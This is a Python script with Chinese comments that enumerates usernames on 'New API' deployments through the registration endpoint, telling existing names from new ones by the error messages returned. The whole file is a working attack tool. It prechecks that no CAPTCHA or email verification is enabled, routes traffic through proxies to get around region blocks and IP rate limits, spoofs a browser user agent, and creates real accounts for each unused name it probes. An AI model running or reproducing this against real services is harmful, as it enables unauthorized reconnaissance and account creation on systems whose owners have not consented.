#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
New API /api/user/register 用户名存在性枚举 oracle
判据：
  已存在 -> {"message":"Username already exists or has been deleted","success":false}
  不存在 -> {"message":"","success":true}   <-- 会真的建号！每个名只打一次并记账
注意：
  - 口令必须 >=8 位，否则先被 min tag 校验拦下，无法判存在性
  - 目标通常只对特定地区出口放行，需 --proxy 指定可用出口
  - /api/user/* 有 IP 级限流（429），保持 rate>=1.5s 并轮换出口
用法：
  python newapi_register_user_enum.py --base https://TARGET --proxy http://1.2.3.4:8080 names.txt
"""
import argparse, json, random, string, sys, time
import requests

PWD = "Probe!2345x"          # >=8 位
EMAIL = "not-an-email"       # 该分支不校验邮箱格式（email_verification=false 时）

def rand_name(n=8):
    return "zh_probe_" + "".join(random.choice(string.ascii_lowercase) for _ in range(n))

def post(base, path, payload, proxy, ua):
    p = {"http": proxy, "https": proxy} if proxy else None
    return requests.post(base.rstrip("/") + path, json=payload,
                         proxies=p, timeout=30,
                         headers={"User-Agent": ua, "Content-Type": "application/json"},
                         verify=False)

def precheck(base, proxy, ua):
    p = {"http": proxy, "https": proxy} if proxy else None
    r = requests.get(base.rstrip("/") + "/api/status", proxies=p, timeout=30, verify=False,
                     headers={"User-Agent": ua})
    d = (r.json() or {}).get("data", {})
    print("[*] version:", d.get("version"))
    for k in ("register_enabled", "password_register_enabled", "email_verification", "turnstile_check"):
        print(f"[*] {k} = {d.get(k)}")
    ok = d.get("register_enabled") and not d.get("email_verification") and not d.get("turnstile_check")
    if not ok:
        print("[!] 前置不满足：注册关闭 / 需邮箱验证 / 有 Turnstile，本链不成立")
    return ok

def classify(r):
    try:
        j = r.json()
    except Exception:
        return "UNKNOWN", r.status_code, r.text[:200]
    msg = (j.get("message") or "")
    if "already exists" in msg:
        return "EXISTS", r.status_code, msg
    if j.get("success") is True:
        return "NEW", r.status_code, msg
    if "'min' tag" in msg:
        return "BAD_PWD", r.status_code, msg
    if r.status_code == 429:
        return "RATELIMIT", r.status_code, msg
    return "UNKNOWN", r.status_code, msg or r.text[:200]

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("names_file")
    ap.add_argument("--base", required=True)
    ap.add_argument("--proxy", default=None, help="http://ip:port 中国大陆出口")
    ap.add_argument("--rate", type=float, default=1.5, help="每请求间隔秒（默认 1.5）")
    ap.add_argument("--ua", default="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0")
    args = ap.parse_args()

    requests.packages.urllib3.disable_warnings()
    if not precheck(args.base, args.proxy, args.ua):
        return 1

    # 先做真假分叉自检：一个几乎必然存在的常见名 vs 一个随机名
    for name in ("root", rand_name()):
        r = post(args.base, "/api/user/register",
                 {"username": name, "password": PWD, "email": EMAIL}, args.proxy, args.ua)
        print(f"[selftest] {name:20s} -> {classify(r)}")
        time.sleep(args.rate)

    names = [l.strip() for l in open(args.names_file, encoding="utf-8") if l.strip() and not l.startswith("#")]
    created = []
    for name in names:
        try:
            r = post(args.base, "/api/user/register",
                     {"username": name, "password": PWD, "email": EMAIL}, args.proxy, args.ua)
        except Exception as e:
            print(f"{name}\tERROR\t{e}")
            time.sleep(args.rate * 2)
            continue
        verdict, code, msg = classify(r)
        if verdict == "NEW":
            created.append(name)
        print(f"{name}\t{verdict}\t{code}\t{msg[:120]}")
        time.sleep(args.rate)

    print("\n[+] 存在账号:", [n for n in names if n not in created])
    print("[!] 本次新建（判为不存在，已占名）:", created)
    return 0

if __name__ == "__main__":
    sys.exit(main())